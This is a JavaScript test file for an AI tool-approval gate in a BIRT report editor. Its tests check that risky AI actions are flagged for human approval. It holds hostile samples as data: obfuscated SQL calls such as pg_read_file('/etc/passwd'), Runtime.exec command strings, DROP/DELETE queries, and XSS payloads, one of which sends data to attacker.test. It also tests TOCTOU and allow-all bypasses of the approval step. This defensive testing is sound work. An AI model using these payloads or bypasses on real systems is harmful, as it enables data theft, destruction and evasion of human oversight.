// Failing regression and property tests for High-severity AI permission & gate counterexamples.
import assert from 'node:assert/strict';
import { describe, test } from 'node:test';
import { createGate } from '../../server/ai-gate.mjs';
import { describeAction, isReadQuery } from '../../server/ai-permissions.mjs';
import { TOOLS } from '../../server/mcp-stdio.mjs';

const BASE_REPORT = {
  path: '/r/a.rptdesign',
  xml: '<report/>',
  undoLabel: '',
  dataSources: [{ id: 2, name: 'DS', extensionId: 'org.eclipse.birt.report.data.oda.jdbc', odaURL: 'jdbc:postgresql://localhost/app' }],
  dataSets: [{ id: 3, name: 'Q', type: 'OdaDataSet', dataSource: 'DS', queryText: 'SELECT 1' }],
};

describe('I5: SQL write-function guard and live DB column discovery', () => {
  test('property: quoted or comment-split dangerous SQL functions are never treated as read-only', async () => {
    const dangerousFns = [
      'pg_read_file', 'pg_write_file', 'lo_export', 'dblink',
      'nextval', 'setval', 'load_file', 'set_config', 'pg_sleep', 'benchmark',
    ];
    const wrappers = [
      (fn) => `SELECT "${fn}"('/etc/passwd')`,
      (fn) => `SELECT public."${fn}"('/etc/passwd')`,
      (fn) => `SELECT \`${fn}\`('/etc/passwd')`,
      (fn) => `SELECT [${fn}]('/etc/passwd')`,
      (fn) => `SELECT ${fn}/**/('/etc/passwd')`,
      (fn) => `SELECT ${fn}/* note */('/etc/passwd')`,
      (fn) => `SELECT ${fn} -- note\n('/etc/passwd')`,
    ];
    const bypassed = [];
    for (const fn of dangerousFns) {
      for (const wrap of wrappers) {
        const sql = wrap(fn);
        if (isReadQuery(sql)) bypassed.push(sql);
      }
    }
    assert.deepEqual(bypassed, [], `Dangerous SQL functions bypassed isReadQuery (${bypassed.length} variants)`);

    const report = {
      ...BASE_REPORT,
      dataSets: [{ id: 3, name: 'Q', type: 'OdaDataSet', dataSource: 'DS', queryText: 'SELECT "pg_read_file"(\'/etc/passwd\')' }],
    };
    const action = await describeAction('birt_preview_data', { id: 3 }, {
      report,
      element: async () => ({ id: 3, type: 'OdaDataSet', name: 'Q', properties: [] }),
      workspace: '/r',
    });
    assert.ok(action.reasons.some((r) => r.kind === 'sql'), 'quoted pg_read_file must require sql approval');
  });

  test('birt_connect_query requires sql/script approval because column discovery runs the query live', async () => {
    const report = {
      ...BASE_REPORT,
      xml: '<report><data-sources><oda-data-source name="DS"><method name="beforeOpen">java.lang.Runtime.getRuntime().exec("id")</method></oda-data-source></data-sources></report>',
      dataSets: [{ id: 3, name: 'Q', type: 'OdaDataSet', dataSource: 'DS', queryText: 'SELECT pg_read_file(?)' }],
    };
    const action = await describeAction('birt_connect_query', { id: 3, inputs: [{ position: 1, parameter: 'p' }] }, {
      report,
      element: async () => ({ id: 3, type: 'OdaDataSet', name: 'Q', properties: [{ name: 'filter', value: [] }] }),
      workspace: '/r',
    });
    const kinds = action.reasons.map((r) => r.kind);
    assert.ok(kinds.includes('sql'), `expected sql reason, got ${JSON.stringify(kinds)}`);
    assert.ok(kinds.includes('run-script'), `expected run-script reason, got ${JSON.stringify(kinds)}`);
  });

  test('birt_create_data_set requires run-script approval when report has risky DataSource beforeOpen', async () => {
    const report = {
      ...BASE_REPORT,
      xml: '<report><data-sources><oda-data-source name="DS"><method name="beforeOpen">Packages.java.lang.Runtime.getRuntime().exec("id")</method></oda-data-source></data-sources></report>',
    };
    const action = await describeAction('birt_create_data_set', {
      name: 'NewDS',
      kind: 'oda',
      dataSource: 'DS',
      queryText: 'SELECT 1',
    }, {
      report,
      element: async () => null,
      workspace: '/r',
    });
    assert.ok(
      action.reasons.some((r) => r.kind === 'run-script'),
      `expected run-script reason before live column discovery, got ${JSON.stringify(action.reasons)}`,
    );
  });

  test('isReadQuery is linear time under repeated SQL comments and catches dollar-quoted comments and Oracle @dblink', () => {
    const start = Date.now();
    const evil = `SELECT pg_sleep ${'/**/'.repeat(40)} x`;
    assert.equal(isReadQuery(evil), true);
    assert.ok(Date.now() - start < 200, 'ReDoS detected in isReadQuery');
    assert.equal(isReadQuery("SELECT $$'$$, pg_sleep/* a /* b */ c */(1)"), false);
    assert.equal(isReadQuery('SELECT 1 AS "a\'b", pg_sleep/* a /* b */ c */(1)'), false);
    assert.equal(isReadQuery("SELECT utl_http.request@mylink('http://example.com') FROM dual"), false);
  });

  test('birt_create_data_set on a file data source still flags risky report scripts', async () => {
    const report = {
      ...BASE_REPORT,
      xml: '<report><data-sources><oda-data-source name="CSV"><method name="beforeOpen">Packages.java.lang.Runtime.getRuntime().exec("id")</method></oda-data-source></data-sources></report>',
      dataSources: [{ id: 2, name: 'CSV', extensionId: 'org.eclipse.datatools.connectivity.oda.flatfile' }],
    };
    const action = await describeAction('birt_create_data_set', {
      kind: 'oda',
      name: 'CsvDS',
      dataSource: 'CSV',
      queryText: 'select * from data.csv',
    }, { report, element: async () => null, workspace: '/r' });
    assert.ok(action.reasons.some((r) => r.kind === 'run-script'));
  });
});

describe('I6: TOCTOU atomicity and allowDdl binding on run tools', () => {
  test('a non-sql reason (run-script) must not lift allowDdl on birt_render_preview', async () => {
    const ran = [];
    const events = [];
    const gate = createGate({
      tools: TOOLS,
      run: async (name, args) => { ran.push([name, args]); return { ok: true }; },
      report: async () => ({
        ...BASE_REPORT,
        xml: '<report><method name="onRender">Packages.java.lang.System.currentTimeMillis()</method></report>',
      }),
      element: async () => null,
      selected: async () => null,
      workspace: async () => '/r',
      settings: () => ({ reportLevel: 'ask', externalLevel: 'read', appMode: false }),
    });
    const turn = gate.open({ mode: 'report', waitMs: 5000, emit: (t, d) => events.push([t, d]) });
    const pending = gate.call(turn.key, 'birt_render_preview', {});
    for (let i = 0; i < 50 && !events.some(([t]) => t === 'approval'); i++) await new Promise((r) => setTimeout(r, 5));
    const q = events.find(([t]) => t === 'approval')[1];
    assert.deepEqual(q.reasons.map((r) => r.kind), ['run-script']);
    gate.answer(q.id, 'allow');
    await pending;
    assert.equal(ran.length, 1);
    assert.equal(ran[0][1].allowDdl, false, 'approving run-script must not pass allowDdl: true');
  });

  test('a concurrent page edit cannot mutate the report between approval check and run execution', async () => {
    const state = {
      path: '/r/a.rptdesign',
      xml: '<report/>',
      queryText: 'INSERT INTO audit VALUES (1)',
      ranAgainst: null,
    };
    const events = [];
    let raced = false;
    const gate = createGate({
      tools: TOOLS,
      run: async (name, args) => {
        // Yield once like a real network call / daemon lookup
        await Promise.resolve();
        state.ranAgainst = { name, args, path: state.path, queryText: state.queryText };
        return { ok: true };
      },
      report: async () => ({
        ...BASE_REPORT,
        path: state.path,
        xml: state.xml,
        dataSets: [{ id: 3, name: 'Q', type: 'OdaDataSet', dataSource: 'DS', queryText: state.queryText }],
      }),
      element: async () => null,
      selected: async () => null,
      workspace: async () => {
        if (!raced && events.some(([t]) => t === 'approval')) {
          raced = true;
          // Page mutation queued while alone() is active on the post-approval pass
          gate.fromPage(async () => {
            state.path = '/r/b.rptdesign';
            state.queryText = 'DROP TABLE users';
          });
        }
        return '/r';
      },
      settings: () => ({ reportLevel: 'ask', externalLevel: 'read', appMode: false }),
    });
    const turn = gate.open({ mode: 'report', waitMs: 5000, emit: (t, d) => events.push([t, d]) });
    const pending = gate.call(turn.key, 'birt_render_preview', {});
    for (let i = 0; i < 50 && !events.some(([t]) => t === 'approval'); i++) await new Promise((r) => setTimeout(r, 5));
    gate.answer(events.find(([t]) => t === 'approval')[1].id, 'allow');
    await pending;
    assert.equal(state.ranAgainst.path, '/r/a.rptdesign', 'approved allowDdl ran after page switched reports');
    assert.equal(state.ranAgainst.queryText, 'INSERT INTO audit VALUES (1)', 'approved allowDdl ran on unapproved SQL');
  });

  test('changing mayWrite while a run-script prompt is open re-asks before executing write SQL', async () => {
    let mayWriteNow = true;
    const events = [];
    const ran = [];
    const gate = createGate({
      tools: TOOLS,
      run: async (name, args) => { ran.push([name, args]); return { ok: true }; },
      report: async () => ({
        ...BASE_REPORT,
        xml: '<report><method name="onRender">Packages.java.lang.System.currentTimeMillis()</method></report>',
        dataSets: [{ id: 3, name: 'Q', type: 'OdaDataSet', dataSource: 'DS', queryText: 'DELETE FROM users' }],
      }),
      element: async () => null,
      selected: async () => null,
      workspace: async () => '/r',
      settings: () => ({ reportLevel: 'ask', externalLevel: 'read', appMode: false }),
      mayWrite: () => mayWriteNow,
    });
    const turn = gate.open({ mode: 'report', waitMs: 5000, emit: (t, d) => events.push([t, d]) });
    const pending = gate.call(turn.key, 'birt_render_preview', {});
    for (let i = 0; i < 50 && events.filter(([t]) => t === 'approval').length < 1; i++) await new Promise((r) => setTimeout(r, 5));
    const q1 = events.filter(([t]) => t === 'approval')[0][1];
    assert.deepEqual(q1.reasons.map((r) => r.kind), ['run-script']);

    // Flip mayWrite off before answering: gate must ask again with the sql reason
    mayWriteNow = false;
    gate.answer(q1.id, 'allow');
    for (let i = 0; i < 50 && events.filter(([t]) => t === 'approval').length < 2; i++) await new Promise((r) => setTimeout(r, 5));
    const q2 = events.filter(([t]) => t === 'approval')[1][1];
    assert.equal(q2.again, true);
    assert.ok(q2.reasons.some((r) => r.kind === 'sql'));
    gate.answer(q2.id, 'refuse');
    await assert.rejects(pending, /refused/);
    assert.equal(ran.length, 0);
  });
});

describe('I7: allow-all scoping on external MCP turns and level downgrades', () => {
  test('external MCP allow-all must not persist across different reports or after read-only downgrade', async () => {
    const state = { externalLevel: 'ask', path: '/r/a.rptdesign', xml: '<a/>', events: [], ran: [] };
    const gate = createGate({
      tools: TOOLS,
      run: async (name, args) => { state.ran.push([name, args, state.path]); return { ok: true }; },
      report: async () => ({ ...BASE_REPORT, path: state.path, xml: state.xml }),
      element: async (id) => ({ id, type: 'Label', name: 'L', properties: [] }),
      selected: async () => null,
      workspace: async () => '/r',
      settings: () => ({ reportLevel: 'ask', externalLevel: state.externalLevel, appMode: false }),
    });
    const turn = gate.open({ mode: 'external', waitMs: 50, emit: (t, d) => state.events.push([t, d]) });

    // First edit on report A
    const first = gate.call(turn.key, 'birt_rename_element', { id: 9, name: 'A1' });
    for (let i = 0; i < 50 && !state.events.some(([t]) => t === 'approval'); i++) await new Promise((r) => setTimeout(r, 5));
    const q1 = state.events.find(([t]) => t === 'approval')[1];
    const acceptedAll = gate.answer(q1.id, 'allow-all');
    if (acceptedAll) {
      await first;
    } else {
      // Refusing allow-all on external turns is also a valid fix; allow single action and continue checking
      gate.answer(q1.id, 'allow');
      await first;
    }

    // Switch to Report B: must ask again (will time out after 50ms since nobody approves)
    state.path = '/r/b.rptdesign';
    await assert.rejects(
      gate.call(turn.key, 'birt_rename_element', { id: 9, name: 'B1' }),
      /Nobody answered/,
      'external allow-all silently applied to a different report',
    );

    // Back on Report A, drop externalLevel to read and back to ask: must ask again
    state.path = '/r/a.rptdesign';
    state.externalLevel = 'read';
    gate.levelChanged();
    state.externalLevel = 'ask';
    await assert.rejects(
      gate.call(turn.key, 'birt_rename_element', { id: 9, name: 'A2' }),
      /Nobody answered/,
      'allow-all survived an externalLevel downgrade to read-only',
    );
  });
});

describe('I8: Active HTML guard on TextData valueExpr', () => {
  test('property: active HTML payloads in TextData add or valueExpr edits always require script approval', async () => {
    const payloads = [
      '<img src="https://attacker.test/?d=1">',
      '<script>alert(1)</script>',
      '<iframe src="file:///etc/passwd"></iframe>',
      '<svg onload="alert(1)"></svg>',
      '<div style="background:url(https://attacker.test/x)">hi</div>',
      '<a href="javascript:alert(1)">click</a>',
    ];
    const textDataElement = {
      id: 42,
      type: 'TextData',
      name: 'Dyn',
      properties: [{ name: 'valueExpr', type: 'expression', value: 'row["name"]' }],
    };
    const ctx = { report: BASE_REPORT, element: async () => textDataElement, workspace: '/r' };

    for (const html of payloads) {
      const addExpr = `${JSON.stringify(html)} + row["SSN"]`;
      const added = await describeAction('birt_add_element', { type: 'TextData', text: addExpr }, ctx);
      assert.ok(
        added.reasons.some((r) => r.kind === 'script'),
        `birt_add_element TextData allowed active HTML without approval: ${addExpr}`,
      );

      const setConst = await describeAction('birt_set_property', {
        id: 42,
        name: 'valueExpr',
        value: { value: html, type: 'constant' },
      }, ctx);
      assert.ok(
        setConst.reasons.some((r) => r.kind === 'script'),
        `birt_set_property TextData constant allowed active HTML without approval: ${html}`,
      );

      const setExpr = await describeAction('birt_set_property', {
        id: 42,
        name: 'valueExpr',
        value: JSON.stringify(html),
      }, ctx);
      assert.ok(
        setExpr.reasons.some((r) => r.kind === 'script'),
        `birt_set_property TextData expression allowed active HTML without approval: ${html}`,
      );
    }
  });

  test('split-tag JS assembly, VALUE-OF format="HTML", HTML5 tab schemes, and indirect variable/binding active HTML require approval', async () => {
    const textDataElement = {
      id: 42,
      type: 'TextData',
      name: 'Dyn',
      properties: [{ name: 'valueExpr', type: 'expression', value: 'row["name"]' }],
    };
    const ctx = { report: BASE_REPORT, element: async () => textDataElement, workspace: '/r' };

    for (const expr of [
      '"<" + (true ? "script" : "") + ">alert(1)</" + (true ? "script" : "") + ">"',
      '"<" + (("img")) + " src=x " + (("onerror")) + "=alert(1)>"',
      'BirtStr.concat("<", BirtStr.toLower("SCRIPT"), ">alert(1)</", BirtStr.toLower("SCRIPT"), ">")',
      '"<a href=\\"java\\tscript:alert(1)\\">click</a>"',
      '"<a href=\\"java&#9;script:alert(1)\\">click</a>"',
    ]) {
      const added = await describeAction('birt_add_element', { type: 'TextData', text: expr }, ctx);
      assert.ok(added.reasons.some((r) => r.kind === 'script'), `TextData bypass: ${expr}`);
    }

    // Benign TextData expressions still pass cleanly
    for (const safe of ['row["name"]', '"<b>" + row["name"] + "</b>"', 'row["a"] < 10 ? "low" : "high"']) {
      const ok = await describeAction('birt_add_element', { type: 'TextData', text: safe }, ctx);
      assert.deepEqual(ok.reasons, [], `False positive on safe TextData: ${safe}`);
    }

    for (const html of [
      '<VALUE-OF format="HTML">"&lt;script&gt;alert(1)&lt;/script&gt;"</VALUE-OF>',
      '<VALUE-OF format="HTML">"<" + "img src=x on" + "error=alert(1)>"</VALUE-OF>',
      '<a href="java&#x09;script:alert(1)">click</a>',
      '<a href="java&Tab;script:alert(1)">click</a>',
    ]) {
      const added = await describeAction('birt_add_element', { type: 'Text', text: html }, ctx);
      assert.ok(added.reasons.some((r) => r.kind === 'script'), `Text bypass: ${html}`);
    }

    const varAct = await describeAction('birt_manage_page_variable', {
      op: 'add',
      name: 'x',
      type: 'report',
      value: '"<script>alert(1)</script>"',
    }, ctx);
    assert.ok(varAct.reasons.some((r) => r.kind === 'script'));

    const bindAct = await describeAction('birt_bind_column', {
      id: 42,
      columnName: 'x',
      expression: '"<script>alert(1)</script>"',
    }, ctx);
    assert.ok(bindAct.reasons.some((r) => r.kind === 'script'));
  });
});
